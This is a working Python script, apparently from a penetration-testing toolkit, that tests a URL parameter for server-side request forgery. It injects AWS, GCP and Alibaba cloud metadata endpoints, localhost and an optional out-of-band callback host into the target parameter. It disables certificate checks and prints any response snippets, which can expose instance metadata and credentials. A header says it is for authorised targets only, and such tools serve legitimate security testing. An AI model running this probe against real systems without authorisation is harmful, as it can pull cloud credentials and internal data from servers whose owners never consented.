# @name ssrf_probe
# @lang python
# @tags web,ssrf,probe,oob
# @risk high
# @purpose Test a URL-consuming parameter for SSRF by pointing it at an out-of-band collaborator and at cloud metadata endpoints, reporting response diffs. You supply the OOB host; no built-in callback. Authorized targets only.
# @params env URL=http(s)://host/path?u=X (required); PARAM=name (required); OOB=your-collaborator-host (optional); TIMEOUT=secs (default 12)
# @output jsonl
import json, os, sys, ssl, time, urllib.request, urllib.error, urllib.parse as up
def jline(**k): print(json.dumps(k, ensure_ascii=False), flush=True)
url = os.environ.get("URL") or (sys.argv[1] if len(sys.argv) > 1 else "")
param = os.environ.get("PARAM") or (sys.argv[2] if len(sys.argv) > 2 else "")
if not url or not param: jline(error="URL and PARAM required"); sys.exit(2)
oob = os.environ.get("OOB", ""); timeout = float(os.environ.get("TIMEOUT", "12"))
ua = os.environ.get("UA", "Mozilla/5.0 Chrome/157.0.0.0")
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
parts = up.urlsplit(url); q = dict(up.parse_qsl(parts.query, keep_blank_values=True))
if param not in q: jline(error="param %r not in query" % param); sys.exit(0)
def req(val):
    q2 = dict(q); q2[param] = val
    u = up.urlunsplit((parts.scheme, parts.netloc, parts.path, up.urlencode(q2), parts.fragment))
    t0 = time.time()
    try:
        r = urllib.request.urlopen(urllib.request.Request(u, headers={"User-Agent": ua, "Connection": "close"}), timeout=timeout, context=ctx)
        return r.status, r.read(100000), time.time() - t0, None
    except urllib.error.HTTPError as e:
        return e.code, (e.read(100000) if hasattr(e, "read") else b""), time.time() - t0, None
    except Exception as e:
        return None, b"", time.time() - t0, str(e)
targets = [("baseline-local", "http://127.0.0.1/"),
           ("aws-metadata", "http://169.254.169.254/latest/meta-data/"),
           ("gcp-metadata", "http://metadata.google.internal/computeMetadata/v1/"),
           ("alibaba-metadata", "http://100.100.100.200/latest/meta-data/")]
if oob:
    oob_url = oob if oob.startswith("http") else "http://" + oob
    targets.insert(0, ("oob-collaborator", oob_url + "/ssrf-" + str(int(time.time()))))
for label, t in targets:
    st, body, sec, err = req(t)
    snippet = body[:120].decode("latin-1", "replace") if body else ""
    jline(test=label, target=t, status=st, length=len(body), seconds=round(sec, 2),
          error=err, snippet=snippet,
          note="check your OOB logs for a hit" if label == "oob-collaborator" else "")
jline(summary=True, param=param, hint="A 200 with metadata-like body, or an OOB callback, confirms SSRF.")
